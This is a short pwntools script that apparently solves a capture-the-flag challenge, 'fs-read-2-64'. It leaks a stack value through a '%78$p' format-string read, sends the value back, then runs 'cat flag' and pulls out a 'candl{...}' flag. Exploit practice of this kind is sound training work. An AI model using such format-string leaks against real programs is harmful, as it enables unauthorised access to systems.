from pwn import *
import re

elf = ELF('fs-read-2-64')
io = elf.process()

# (rbp-0x1c - rsp+8) / 8 to reach the random value
io.sendlineafter(b"first:", b"%78$p")

# leak the random value
io.recvuntil(b"Hello 0x")
temp = io.recvline().strip().decode()
leak = temp[:8] # only need the first 4 bytes

# payload
io.sendline(leak.encode())

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
